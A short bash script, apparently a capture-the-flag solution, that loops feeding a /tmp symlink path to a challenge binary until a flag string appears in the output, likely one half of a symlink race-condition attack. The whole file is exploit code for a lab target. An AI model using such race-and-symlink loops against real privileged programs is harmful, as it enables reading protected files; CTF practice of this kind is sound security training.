#!/bin/bash

BINARY="/challenge/challenge"
SYMLINK="/tmp/cris_nome_esquesito/test_symlink"

while true; do
    OUTPUT=$(printf "%s\n" "$SYMLINK" | "$BINARY")

    # Use grep to check for SSoft{...} in the output
    FLAG=$(printf "%s\n" "$OUTPUT" | grep -o '{[^}]*}')

    if [[ -n "$FLAG" ]]; then
        echo "[+] FLAG FOUND: $FLAG"
        break
    fi
    echo $OUTPUT
done
